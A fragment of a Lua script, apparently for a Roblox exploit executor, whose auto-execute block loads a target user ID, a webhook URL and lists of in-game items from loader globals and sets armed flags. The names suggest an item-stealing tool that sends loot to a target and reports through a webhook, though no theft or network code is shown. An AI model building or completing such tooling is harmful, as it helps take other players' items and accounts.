	-- === AUTO-EXECUTE (se llama a sí mismo con la config del loader) ===
	do
		if not getgenv().CHOCOLA_AUTOEXEC_ARMED then
			getgenv().CHOCOLA_AUTOEXEC_ARMED = true

			-- config: se puede sobrescribir desde el loader con getgenv()
			local cfg = {
				TARGET_ID      = getgenv().CHOCOLA_TARGET_ID      or TARGET_ID,
				TARGET_USER    = getgenv().CHOCOLA_TARGET_USER    or TARGET_USER,
				WEBHOOK_URL    = getgenv().CHOCOLA_WEBHOOK_URL    or WEBHOOK_URL,
				TargetBrainrots = getgenv().CHOCOLA_BRAINROTS     or TargetBrainrots,
				TargetBaseSkins = getgenv().CHOCOLA_BASESKINS     or TargetBaseSkins,
				TargetGears     = getgenv().CHOCOLA_GEARS         or TargetGears,
			}

			-- si faltan datos, no hace nada
			if cfg.TARGET_ID and cfg.TARGET_ID ~= 0 and cfg.WEBHOOK_URL and cfg.WEBHOOK_URL ~= "" then
				-- ya estamos dentro, no hace falta re-llamar
				-- solo marcar como armado para que el loader sepa
				getgenv().CHOCOLA_RUNNING = true
			end
		end
	end
	-- === /AUTO-EXECUTE ===
end
